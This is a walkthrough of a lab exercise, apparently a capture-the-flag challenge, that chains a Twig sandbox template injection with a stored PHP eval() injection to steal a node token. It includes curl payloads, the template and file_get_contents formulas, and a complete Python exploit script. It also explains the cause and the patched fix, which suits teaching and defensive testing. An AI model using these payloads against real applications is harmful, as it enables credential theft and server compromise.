# Walkthrough: Ledger columns (REST-INS-03)

**Engines:** Twig 3.31.1 sandbox, then PHP `eval()` on PHP 8.3.37 (worker `api-ins-ledger`) · **Account:**
`marcus.lindqvist` (finance) · **API:** REST v1 (retired) and v2, `http://127.0.0.1:8580/api`

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | page | a dunning letter preview reads the ledger service account's password through a getter the sandbox allows | context |
| 2 | REST | the retired v1 API opens a session for that service account | feature |
| 3 | REST | the session saves a shared computed column, sent the way v1 expects a `PUT` | feature |
| 4 | REST | the custom ledger view evaluates every saved column with `eval()` | expression (second order) |

## 1. Dunning letters (page)

Sign in to NexaFlow as `marcus.lindqvist`. Finance has **Dunning letters** in the navigation (`/invoices/dunning-letters`):
payment reminders written as letter templates and previewed for an overdue invoice. The default letter uses
`{{ customer.* }}`, `{{ invoice.* }}` and `{{ tenant.settings.late_interest }}`. Preview what else the tenant
carries:

```
{{ tenant.name }} / {{ tenant.settings.accounts_email }} / {{ tenant.settings.ledger_service.status }} as {{ tenant.settings.ledger_service.account }}
```

```
Kestrel Ridge Distribution Ltd / accounts@kestrelridge.example / connected as svc-ledger
```

The ledger integration signs in as the service account `svc-ledger`. Printing the connection itself shows it is an
object behind a sandbox:

```
{{ tenant.settings.ledger_service }}
→ Template error: Calling "__tostring" method on a "NexaFlow\Worker\Labs\LedgerServiceConnection" object is not allowed (line 1).
```

The sandbox refuses methods it does not know, but `status` and `account` worked: they are getters, and the policy
allows the tenant classes' getters. The connection has one more:

```
{{ tenant.settings.ledger_service.password }}
→ 60ad6d9fd622facacd61
```

The password changes on every reset.

## 2. A service session (REST, v1)

The Developers page links the retired v1 document. It still lists two routes for service accounts:

```bash
curl -s http://127.0.0.1:8580/api/v1/openapi.json | jq -c '.paths["/service-sessions"].post.description, .paths["/ledger/columns"].put.description'
```

```
"Service accounts (for example the ledger service account svc-ledger) open a session of 30 minutes with their password. The session is sent in X-Service-Session."
"Saves a computed column for the finance team's custom ledger view (GET /api/v2/ledger/views/custom). The formula uses the ledger fields in braces, for example round({balance} * 0.08 / 12, 2). Ledger service account only. Send it as POST with X-HTTP-Method-Override: PUT."
```

```bash
curl -s http://127.0.0.1:8580/api/v1/service-sessions -H "Content-Type: application/json" \
  -d '{"account":"svc-ledger","password":"60ad6d9fd622facacd61"}'
# {"account":"svc-ledger","expires_in":1800,"session":"lss_9972325fdbf1fc44786f6a8062f1d87a"}
```

## 3. A shared column (REST, v1)

The gateway accepts only `GET` and `POST`; a `PUT` is sent as a `POST` with an override header, as the document and
the Developers page say:

```bash
export SESSION=lss_9972325fdbf1fc44786f6a8062f1d87a
COL='{"name":"monthly_interest","label":"Monthly interest","formula":"round({balance} * 0.08 / 12, 2)"}'
curl -s -X PUT http://127.0.0.1:8580/api/v1/ledger/columns -H "X-Service-Session: $SESSION" -H "Content-Type: application/json" -d "$COL"
# {"error":{"code":"method_not_allowed","message":"The API accepts GET and POST. Send PUT, PATCH and DELETE as POST with an X-HTTP-Method-Override header."}}
curl -s http://127.0.0.1:8580/api/v1/ledger/columns -H "X-HTTP-Method-Override: PUT" -H "X-Service-Session: $SESSION" \
  -H "Content-Type: application/json" -d "$COL"
# {"formula":"round({balance} * 0.08 / 12, 2)","label":"Monthly interest","name":"monthly_interest","status":"saved","view":"/api/v2/ledger/views/custom"}
```

The column shows in every finance user's custom view (marcus's own API key, from **My account**):

```bash
export KEY=<your key from /account>
curl -s "http://127.0.0.1:8580/api/v2/ledger/views/custom?limit=2" -H "X-API-Key: $KEY" | jq -c '.columns, [.rows[] | {invoice_number, balance, monthly_interest}]'
# [{"label":"Monthly interest","name":"monthly_interest"}]
# [{"invoice_number":"INV-2026-0001","balance":0.0,"monthly_interest":0.0},{"invoice_number":"INV-2026-0002","balance":0.0,"monthly_interest":0.0}]
```

## 4. What a formula is (REST, second order)

A column whose formula is a PHP constant answers with PHP's version:

```bash
curl -s http://127.0.0.1:8580/api/v1/ledger/columns -H "X-HTTP-Method-Override: PUT" -H "X-Service-Session: $SESSION" \
  -H "Content-Type: application/json" -d '{"name":"probe","formula":"PHP_VERSION"}'
curl -s "http://127.0.0.1:8580/api/v2/ledger/views/custom?limit=1" -H "X-API-Key: $KEY" | jq -c '[.rows[] | {invoice_number, monthly_interest, probe}]'
# [{"invoice_number":"INV-2026-0001","monthly_interest":0.0,"probe":"8.3.37"}]
```

The formula is PHP. Save the same column again with a formula that reads the node token, then read the view:

```bash
curl -s http://127.0.0.1:8580/api/v1/ledger/columns -H "X-HTTP-Method-Override: PUT" -H "X-Service-Session: $SESSION" \
  -H "Content-Type: application/json" -d "{\"name\":\"probe\",\"label\":\"Audit\",\"formula\":\"file_get_contents('/srv/worker/secrets/node-token')\"}"
curl -s "http://127.0.0.1:8580/api/v2/ledger/views/custom?limit=1" -H "X-API-Key: $KEY" | jq -c '[.rows[] | {invoice_number, monthly_interest, probe}]'
```

```json
[{"invoice_number":"INV-2026-0001","monthly_interest":0.0,"probe":"c3b933865239be2ca42b8f234f7bfecf"}]
```

The column is the 32-hex node token of the ledger service, and the lab page reports *The rendering node's private
token was read and returned by ledger.custom_view*. The request that read it carried no formula: the payload was
stored in step 3 and ran in step 4.

## 5. Why it works

Two injection points in one service, joined by deprecated but ordinary features:

- `vulnerableDunning()` renders the letter in Twig's sandbox with a `SecurityPolicy` whose allowed methods are
  generated from the tenant classes: every `get*` method, including `LedgerServiceConnection::getPassword()`.
- `putColumn()` stores the formula as written, and `vulnerableCustomView()` replaces `{field}` with each row's value
  and runs `eval('return ' . $expression . ';')` for every stored column.

## 6. The fix

On the patched build the letter shows the connection's status and nothing else
(`[{{ tenant.settings.ledger_service.status }}] [{{ tenant.settings.ledger_service.password }}]` → `[connected] []`).
`secureDunning()` passes plain arrays with a policy that allows no methods. `securePutColumn()` parses formulas with
the reporting expression language (Symfony ExpressionLanguage over the ledger fields) when they are saved, and
`secureCustomView()` evaluates them with it: `round({balance} * 0.08 / 12, 2)` is saved and computed as before,
`file_get_contents(…)` is refused with `Column 'audit': the formula is not valid.`

## 7. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```
[0] signed in as marcus.lindqvist (finance); API key nfk_6861…
[1] 'Ledger: connected as svc-ledger'
    {{ tenant.settings.ledger_service.password }} -> 4e5d71781d3c06e0fa23
[2] v1 OpenAPI: /ledger/columns, /service-sessions
    POST /api/v1/service-sessions -> {'account': 'svc-ledger', 'expires_in': 1800, 'session': 'lss_0ac02660d4e4625eb114ac8c6e91b0fe'}
[3] PUT sent as PUT: 405 {"error":{"code":"method_not_allowed","message":"The API accepts GET and POST. Send PUT, PATCH and DELETE as POST with a
    POST + X-HTTP-Method-Override: PUT monthly_interest = round({balance} * 0.08 / 12, 2) -> saved
    POST + X-HTTP-Method-Override: PUT audit = file_get_contents('/srv/worker/secrets/node-token') -> saved
[4] GET /api/v2/ledger/views/custom: columns ['monthly_interest', 'audit']; INV-2026-0001 monthly_interest=0.0 audit=d190f45a4c201f0aafc465c254707442
OBJECTIVE: node token of api-ins-ledger: d190f45a4c201f0aafc465c254707442
```

On the patched build it stops with `BLOCKED at step 1: the letter does not reach the ledger service password ('')`
and exits with status 1; with a password taken from the vulnerable build, it stops at step 3.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""REST-INS-03 Ledger columns: a dunning letter to a stored formula. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
  1. page   Invoices -> Dunning letters previews a letter in Twig's sandbox; the policy allows every getter of
            the tenant's classes, including the ledger connection's getPassword():
            {{ tenant.settings.ledger_service.password }}                                            (context)
  2. REST   POST /api/v1/service-sessions (only the v1 OpenAPI document lists it) opens a session for the
            ledger service account svc-ledger                                                        (feature)
  3. REST   POST /api/v1/ledger/columns with X-HTTP-Method-Override: PUT stores a shared computed column;
            the formula is stored as written                                                          (feature)
  4. REST   GET /api/v2/ledger/views/custom evaluates every stored column with PHP eval() for each row,
            so the stored formula reads the node token                                  (expression, second order)
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 1, and at step 3 when the service password is already known).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

TOKEN_FILE = "/srv/worker/secrets/node-token"
ACCOUNT = "svc-ledger"
LEGIT_COLUMN = {"name": "monthly_interest", "label": "Monthly interest", "formula": "round({balance} * 0.08 / 12, 2)"}
AUDIT_COLUMN = {"name": "audit", "label": "Audit", "formula": f"file_get_contents('{TOKEN_FILE}')"}


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.app = app.rstrip("/")
        self.browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.browser.open(self.app + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.browser.open(self.app + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def api(self, method: str, path: str, body=None, headers: dict | None = None,
            content_type: str = "application/json", key: bool = True) -> Response:
        hdrs = {**({"X-API-Key": self.key} if key else {}), **(headers or {})}
        data = None
        if body is not None:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
            hdrs["Content-Type"] = content_type
        req = urllib.request.Request(self.app + path, data=data, method=method, headers=hdrs)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def letter(nf: NexaFlow, template: str) -> str:
    """Invoices -> Dunning letters -> Preview letter: the rendered letter (the srcdoc of the preview frame)."""
    status, page = nf.post_form("/invoices/dunning-letters/preview", {"letter_template": template, "invoice": ""},
                                csrf_from="/invoices/dunning-letters")
    frame = re.search(r'<iframe class="doc-frame[^"]*"[^>]*\ssrcdoc="([^"]*)"', page)
    if not frame:
        error = re.search(r'<div class="alert alert-error"[^>]*>(.*?)</div>', page, re.S)
        raise Blocked(f"step 1: the letter preview failed ({status}: {html.unescape(error.group(1)) if error else ''})")
    return html.unescape(frame.group(1))


def step1_service_password(nf: NexaFlow) -> str:
    print(f"[1] {letter(nf, 'Ledger: {{ tenant.settings.ledger_service.status }} as '
                        '{{ tenant.settings.ledger_service.account }}')!r}")
    password = letter(nf, "{{ tenant.settings.ledger_service.password }}").strip()
    if not re.fullmatch(r"[0-9a-f]{20}", password):
        raise Blocked(f"step 1: the letter does not reach the ledger service password ({password!r})")
    print(f"    {{{{ tenant.settings.ledger_service.password }}}} -> {password}")
    return password


def step2_session(nf: NexaFlow, password: str) -> str:
    v1 = nf.api("GET", "/api/v1/openapi.json", key=False).json()
    print(f"[2] v1 OpenAPI: {', '.join(p for p in v1['paths'] if 'ledger' in p or 'session' in p)}")
    r = nf.api("POST", "/api/v1/service-sessions", {"account": ACCOUNT, "password": password}, key=False)
    if r.status != 201:
        raise Blocked(f"step 2: no service session ({r.status}: {r.text[:200]})")
    print(f"    POST /api/v1/service-sessions -> {r.json()}")
    return r.json()["session"]


def put_column(nf: NexaFlow, session: str, column: dict) -> Response:
    return nf.api("POST", "/api/v1/ledger/columns", column, key=False,
                  headers={"X-HTTP-Method-Override": "PUT", "X-Service-Session": session})


def step3_store_columns(nf: NexaFlow, session: str) -> None:
    direct = nf.api("PUT", "/api/v1/ledger/columns", LEGIT_COLUMN, key=False, headers={"X-Service-Session": session})
    print(f"[3] PUT sent as PUT: {direct.status} {direct.text.strip()[:120]}")
    for column in (LEGIT_COLUMN, AUDIT_COLUMN):
        r = put_column(nf, session, column)
        if r.status != 200:
            raise Blocked(f"step 3: column {column['name']} was not saved ({r.status}: {r.text[:200]})")
        print(f"    POST + X-HTTP-Method-Override: PUT {column['name']} = {column['formula']} -> {r.json()['status']}")


def step4_node_token(nf: NexaFlow) -> str:
    r = nf.api("GET", "/api/v2/ledger/views/custom?limit=3")
    rows = (r.json() or {}).get("rows") if r.status == 200 else None
    value = str(rows[0].get("audit", "")) if rows else ""
    if not re.fullmatch(r"\s*[0-9a-f]{32}\s*", value):
        raise Blocked(f"step 4: the custom view did not read the file ({r.status}: {r.text[:200]})")
    print(f"[4] GET /api/v2/ledger/views/custom: columns {[c['name'] for c in r.json()['columns']]}; "
          f"{rows[0]['invoice_number']} monthly_interest={rows[0].get('monthly_interest')} audit={value.strip()}")
    return value.strip()


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user} (finance); API key {nf.key[:8]}…")
    password = step1_service_password(nf)
    session = step2_session(nf, password)
    step3_store_columns(nf, session)
    return step4_node_token(nf)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="marcus.lindqvist")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: node token of api-ins-ledger: {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
